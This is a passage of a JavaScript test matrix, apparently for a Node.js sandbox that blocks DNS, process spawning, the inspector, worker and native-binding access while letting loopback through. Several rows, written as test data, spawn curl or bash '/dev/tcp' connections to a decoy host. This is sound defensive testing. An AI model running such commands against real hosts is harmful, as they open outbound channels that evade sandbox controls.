          const bound = error ? undefined : socket.address().address;
          socket.close();
          return bound === "127.0.0.1" ? resolve(`bound:${bound}`) : reject(error ?? new Error(`bound:${bound}`));
        });
      })
  },
  // ---- dns (ett unikt navn per rad) ---------------------------------------------------------------------------------------------
  { id: "N01", name: "dns_lookup_callback", kind: "blocked", expect: { via: "dns", host: nameOf("n01") }, run: () => callbackOutcome((cb) => dns.lookup(nameOf("n01"), (e) => cb(e))) },
  { id: "N02", name: "dns_lookup_options_callback", kind: "blocked", expect: { via: "dns", host: nameOf("n02") }, run: () => callbackOutcome((cb) => dns.lookup(nameOf("n02"), { all: true }, (e) => cb(e))) },
  { id: "N03", name: "dns_promises_lookup", kind: "blocked", expect: { via: "dns", host: nameOf("n03") }, run: async () => Boolean(await dns.promises.lookup(nameOf("n03"))) },
  { id: "N04", name: "dns_resolve4_callback", kind: "blocked", expect: { via: "dns", host: nameOf("n04") }, run: () => callbackOutcome((cb) => dns.resolve4(nameOf("n04"), (e) => cb(e))) },
  { id: "N05", name: "dns_resolve_generic", kind: "blocked", expect: { via: "dns", host: nameOf("n05") }, run: () => callbackOutcome((cb) => dns.resolve(nameOf("n05"), "A", (e) => cb(e))) },
  { id: "N06", name: "dns_Resolver_instance", kind: "blocked", expect: { via: "dns", host: nameOf("n06") }, run: () => callbackOutcome((cb) => new dns.Resolver().resolve4(nameOf("n06"), (e) => cb(e))) },
  { id: "N07", name: "dns_promises_Resolver_instance", kind: "blocked", expect: { via: "dns", host: nameOf("n07") }, run: async () => Boolean(await new dns.promises.Resolver().resolve4(nameOf("n07"))) },
  { id: "N08", name: "dns_promises_resolve4", kind: "blocked", expect: { via: "dns", host: nameOf("n08") }, run: async () => Boolean(await dns.promises.resolve4(nameOf("n08"))) },
  { id: "N09", name: "dns_lookupService_callback", kind: "blocked", expect: { via: "dns", host: "192.0.2.9" }, run: () => callbackOutcome((cb) => dns.lookupService("192.0.2.9", 80, (e) => cb(e))) },
  { id: "N10", name: "dns_promises_lookupService", kind: "blocked", expect: { via: "dns", host: "192.0.2.10" }, run: async () => Boolean(await dns.promises.lookupService("192.0.2.10", 80)) },
  { id: "N11", name: "named_import_dns_lookup", kind: "blocked", expect: { via: "dns", host: nameOf("n11") }, run: () => callbackOutcome((cb) => namedLookup(nameOf("n11"), (e) => cb(e))) },
  { id: "N12", name: "named_import_dns_promises_lookup", kind: "blocked", expect: { via: "dns", host: nameOf("n12") }, run: async () => Boolean(await namedPromisesLookup(nameOf("n12"))) },
  { id: "N13", name: "named_import_dns_resolve4", kind: "blocked", expect: { via: "dns", host: nameOf("n13") }, run: () => callbackOutcome((cb) => namedResolve4(nameOf("n13"), (e) => cb(e))) },
  { id: "N14", name: "dns_resolveCaa", kind: "blocked", expect: { via: "dns", host: nameOf("n14") }, run: () => callbackOutcome((cb) => dns.resolveCaa(nameOf("n14"), (e) => cb(e))) },
  { id: "N15", name: "dns_resolveTlsa", kind: "blocked", expect: { via: "dns", host: nameOf("n15") }, run: () => callbackOutcome((cb) => dns.resolveTlsa(nameOf("n15"), (e) => cb(e))) },
  { id: "N16", name: "dns_promises_resolveCaa", kind: "blocked", expect: { via: "dns", host: nameOf("n16") }, run: async () => Boolean(await dns.promises.resolveCaa(nameOf("n16"))) },
  { id: "N17", name: "dns_resolveTxt", kind: "blocked", expect: { via: "dns", host: nameOf("n17") }, run: () => callbackOutcome((cb) => dns.resolveTxt(nameOf("n17"), (e) => cb(e))) },
  { id: "N18", name: "dns_reverse", kind: "blocked", expect: { via: "dns", host: "192.0.2.11" }, run: () => callbackOutcome((cb) => dns.reverse("192.0.2.11", (e) => cb(e))) },
  { id: "N19", name: "dns_resolveAny", kind: "blocked", expect: { via: "dns", host: nameOf("n19") }, run: () => callbackOutcome((cb) => dns.resolveAny(nameOf("n19"), (e) => cb(e))) },
  { id: "N20", name: "dns_resolveMx", kind: "blocked", expect: { via: "dns", host: nameOf("n20") }, run: () => callbackOutcome((cb) => dns.resolveMx(nameOf("n20"), (e) => cb(e))) },
  { id: "N21", name: "dns_resolveSrv", kind: "blocked", expect: { via: "dns", host: nameOf("n21") }, run: () => callbackOutcome((cb) => dns.resolveSrv(nameOf("n21"), (e) => cb(e))) },
  { id: "N22", name: "dns_lookup_127_prefix_name", kind: "blocked", expect: { via: "dns", host: "127.0.0.1.matrix.invalid" }, run: () => callbackOutcome((cb) => dns.lookup("127.0.0.1.matrix.invalid", (e) => cb(e))) },
  { id: "N23", name: "dns_Resolver_instance_resolveTlsa", kind: "blocked", expect: { via: "dns", host: nameOf("n23") }, run: () => callbackOutcome((cb) => new dns.Resolver().resolveTlsa(nameOf("n23"), (e) => cb(e))) },
  { id: "N24", name: "dns_promises_Resolver_instance_resolveTxt", kind: "blocked", expect: { via: "dns", host: nameOf("n24") }, run: async () => Boolean(await new dns.promises.Resolver().resolveTxt(nameOf("n24"))) },
  { id: "N25", name: "dns_surface_sweep", kind: "sweep", run: () => dnsSweep() },
  // ---- prosesser ----------------------------------------------------------------------------------------------------------------
  {
    id: "X01", name: "spawn_curl", kind: "blocked", expect: { via: "spawn", host: "curl" },
    run: () => new Promise((resolve, reject) => {
      const child = spawn("curl", ["-s", "-m", "2", `http://${DECOY}:7012/`], { stdio: "ignore" });
      child.once("error", reject);
      child.once("close", () => resolve("closed"));
    })
  },
  {
    id: "X02", name: "spawn_node_dash_e", kind: "blocked", expect: { via: "spawn", host: "node" },
    run: () => new Promise((resolve, reject) => {
      const child = spawn(process.execPath, ["-e", `require('net').connect(7013,'${DECOY}').on('error',()=>{})`], { stdio: "ignore" });
      child.once("error", reject);
      child.once("close", () => resolve("closed"));
    })
  },
  {
    id: "X03", name: "execFile_bash_dev_tcp", kind: "blocked", expect: { via: "spawn", host: "bash:exec" },
    run: () => callbackOutcome((cb) => execFile("bash", ["-c", `exec 3<>/dev/tcp/${DECOY}/7014 && echo hi >&3`], { timeout: 3000 }, (e) => cb(e)))
  },
  {
    id: "X04", name: "spawn_sh_dash_c_dev_tcp", kind: "blocked", expect: { via: "spawn", host: "sh:echo" },
    run: () => new Promise((resolve, reject) => {
      const child = spawn("sh", ["-c", `echo > /dev/tcp/${DECOY}/7015`], { stdio: "ignore" });
      child.once("error", reject);
      child.once("close", () => resolve("closed"));
    })
  },
  { id: "X05", name: "exec_shell_string", kind: "blocked", expect: { via: "spawn", host: "sh:sys-matrix-exec" }, run: () => callbackOutcome((cb) => exec(`sys-matrix-exec http://${DECOY}:7016/`, (e) => cb(e))) },
  { id: "X06", name: "spawnSync", kind: "blocked", expect: { via: "spawn", host: "sys-matrix-spawnsync" }, run: () => spawnSync("sys-matrix-spawnsync", ["x"]).status ?? "done" },
  { id: "X07", name: "execSync", kind: "blocked", expect: { via: "spawn", host: "sh:sys-matrix-execsync" }, run: () => execSync("sys-matrix-execsync --flag", { stdio: "ignore" }) },
  { id: "X08", name: "execFileSync", kind: "blocked", expect: { via: "spawn", host: "sys-matrix-execfilesync" }, run: () => execFileSync("sys-matrix-execfilesync", ["x"], { stdio: "ignore" }) },
  { id: "X09", name: "fork_file", kind: "blocked", expect: { via: "spawn", host: "node" }, run: (ctx) => { fork(ctx.workerFile, [], { stdio: "ignore" }); return "forked"; } },
  { id: "X10", name: "default_import_child_process_spawn", kind: "blocked", expect: { via: "spawn", host: "sys-matrix-defaultimport" }, run: async () => (await import("node:child_process")).default.spawn("sys-matrix-defaultimport", []) },
  // Kommandonavnet i hendelsen: `-c` gir «skall:kommando» kun for et SKALL, og et skall uten `-c` er bare skallet.
  { id: "X11", name: "spawnSync_non_shell_with_dash_c", kind: "blocked", expect: { via: "spawn", host: "sys-matrix-nonshell" }, run: () => spawnSync("sys-matrix-nonshell", ["-c", "x y"]).status ?? "done" },
  { id: "X12", name: "spawnSync_shell_without_dash_c", kind: "blocked", expect: { via: "spawn", host: "sh" }, run: () => spawnSync("sh", ["sys-matrix-script.sh"]).status ?? "done" },
  // process.execve skifter ut prosessbildet (og med det preloaden): samme som å starte en prosess. Radene finnes kun der node har funksjonen (22.15+).
  ...(typeof process.execve === "function"
    ? [
        { id: "X13", name: "process_execve_node", kind: "blocked", expect: { via: "spawn", host: "node", note: "execve" }, run: () => process.execve(process.execPath, [process.execPath, "-e", "process.exit(0)"], {}) },
        { id: "X14", name: "process_execve_sh", kind: "blocked", expect: { via: "spawn", host: "sh:exit", note: "execve" }, run: () => process.execve("/bin/sh", ["sh", "-c", "exit 0"], {}) }
      ]
    : []),
  // En lyttende feilsøker er en fjernkjøringsport: avvist uansett vert (også standardverten og den promise-baserte/navngitte importen).
  { id: "I01", name: "inspector_open_all_interfaces", kind: "blocked", expect: { via: "inspector", host: "0.0.0.0" }, run: () => inspector.open(0, "0.0.0.0") },
  { id: "I02", name: "inspector_open_default_host", kind: "blocked", expect: { via: "inspector", host: "127.0.0.1" }, run: () => inspector.open() },
  { id: "I03", name: "inspector_promises_open", kind: "blocked", expect: { via: "inspector", host: "192.0.2.77", port: "9333" }, run: () => inspectorPromises.open(9333, "192.0.2.77") },
  { id: "I04", name: "inspector_named_import_open", kind: "blocked", expect: { via: "inspector", host: "192.0.2.78", port: "9334" }, run: () => namedInspectorOpen(9334, "192.0.2.78") },
  // ---- worker-tråder ------------------------------------------------------------------------------------------------------------
  { id: "W01", name: "worker_file_default_execArgv", kind: "blocked", expect: { via: "net", host: DECOY, port: "7030" }, run: (ctx) => workerOutcome(ctx.workerFile, { workerData: { host: DECOY, port: 7030 } }) },
  { id: "W02", name: "worker_file_empty_execArgv", kind: "blocked", expect: { via: "net", host: DECOY, port: "7031" }, run: (ctx) => workerOutcome(ctx.workerFile, { execArgv: [], workerData: { host: DECOY, port: 7031 } }) },
  { id: "W03", name: "worker_file_custom_execArgv", kind: "blocked", expect: { via: "net", host: DECOY, port: "7032" }, run: (ctx) => workerOutcome(ctx.workerFile, { execArgv: ["--no-warnings"], workerData: { host: DECOY, port: 7032 } }) },
  { id: "W04", name: "worker_eval", kind: "blocked", expect: { via: "worker", host: "eval" }, run: () => new Worker(`require('net').connect(7033,'${DECOY}')`, { eval: true }) },
  { id: "W05", name: "worker_data_url", kind: "blocked", expect: { via: "worker", host: "data-url" }, run: () => new Worker(new URL("data:text/javascript,console.log(1)")) },
  { id: "W06", name: "worker_data_url_string", kind: "blocked", expect: { via: "worker", host: "data-url" }, run: () => new Worker("data:text/javascript,console.log(1)") },
  // Biblioteker som kjenner igjen en worker på navnet (`Worker.name`) skal fortsatt se en «Worker»: innpakningen skal ikke kunne spores på navnet.
  { id: "W07", name: "worker_constructor_keeps_its_name", kind: "connected", run: () => (Worker.name === "Worker" ? "named_worker" : Promise.reject(new Error(`worker_name:${Worker.name}`))) },
  // ---- native bindinger ---------------------------------------------------------------------------------------------------------
  ...["tcp_wrap", "udp_wrap", "cares_wrap", "pipe_wrap", "tls_wrap", "process_wrap", "spawn_sync"].map((binding, i) => ({
    id: `B0${i + 1}`, name: `process_binding_${binding}`, kind: "blocked", expect: { via: "binding", host: binding }, run: bindingThrows(binding)
  })),
  { id: "B08", name: "process_binding_constants_control", kind: "passes", run: () => Boolean(process.binding("constants")) },
  // ---- loopback som MÅ slippe gjennom (klassifisering) ----------------------------------------------------------------------------
  { id: "C01", name: "fetch_loopback_ip", kind: "connected", run: async (ctx) => (await fetch(`http://127.0.0.1:${ctx.port}/`)).status },
  { id: "C02", name: "fetch_localhost", kind: "connected", run: async (ctx) => (await fetch(`http://localhost:${ctx.port}/`)).status },
  { id: "C03", name: "fetch_localhost_uppercase", kind: "passes", run: async (ctx) => (await fetch(`http://LOCALHOST:${ctx.port}/`)).status },
  { id: "C04", name: "fetch_bracketed_ipv6_loopback", kind: "passes", run: async (ctx) => (await fetch(`http://[::1]:${ctx.port}/`)).status },
  { id: "C05", name: "net_connect_127_range", kind: "passes", run: (ctx) => connectOutcome(net.connect({ host: "127.1.2.3", port: ctx.port })) },
  { id: "C06", name: "net_connect_ipv6_loopback", kind: "passes", run: (ctx) => connectOutcome(net.connect({ host: "::1", port: ctx.port })) },
  { id: "C07", name: "net_connect_ipv6_loopback_expanded", kind: "passes", run: (ctx) => connectOutcome(net.connect({ host: "0:0:0:0:0:0:0:1", port: ctx.port })) },
  { id: "C08", name: "net_connect_ipv4_mapped_loopback", kind: "passes", run: (ctx) => connectOutcome(net.connect({ host: "::ffff:127.0.0.1", port: ctx.port })) },
  { id: "C09", name: "net_connect_unspecified_ipv4", kind: "passes", run: (ctx) => connectOutcome(net.connect({ host: "0.0.0.0", port: ctx.port })) },
  { id: "C10", name: "net_connect_unspecified_ipv6", kind: "passes", run: (ctx) => connectOutcome(net.connect({ host: "::", port: ctx.port })) },
  { id: "C11", name: "net_connect_empty_host", kind: "connected", run: (ctx) => connectOutcome(net.connect({ host: "", port: ctx.port })) },
  { id: "C12", name: "net_connect_port_only", kind: "connected", run: (ctx) => connectOutcome(net.connect(ctx.port)) },
  { id: "C13", name: "net_connect_localhost_name", kind: "connected", run: (ctx) => connectOutcome(net.connect({ host: "localhost", port: ctx.port })) },
  { id: "C14", name: "net_connect_loopback_ip_with_custom_lookup", kind: "connected", run: (ctx) => connectOutcome(net.connect({ host: "127.0.0.1", port: ctx.port, lookup: () => { throw new Error("lookup_must_not_run_for_ip_literals"); } })) },
  { id: "C15", name: "dns_promises_lookup_localhost", kind: "connected", run: async () => Boolean(await dns.promises.lookup("localhost")) },
  { id: "C16", name: "dns_lookup_localhost_callback", kind: "connected", run: () => callbackOutcome((cb) => dns.lookup("localhost", (e) => cb(e))) },
  { id: "C17", name: "dns_lookup_ip_literal", kind: "connected", run: () => callbackOutcome((cb) => dns.lookup("203.0.113.5", (e) => cb(e))) },
  { id: "C18", name: "dns_promises_lookup_ip_literal", kind: "connected", run: async () => Boolean(await dns.promises.lookup("203.0.113.5")) },
  { id: "C19", name: "dns_lookupService_loopback", kind: "passes", run: () => callbackOutcome((cb) => dns.lookupService("127.0.0.1", 80, (e) => cb(e))) },
  { id: "C20", name: "http_request_loopback", kind: "connected", run: (ctx) => httpOutcome(http, { host: "127.0.0.1", port: ctx.port, path: "/" }) }
];
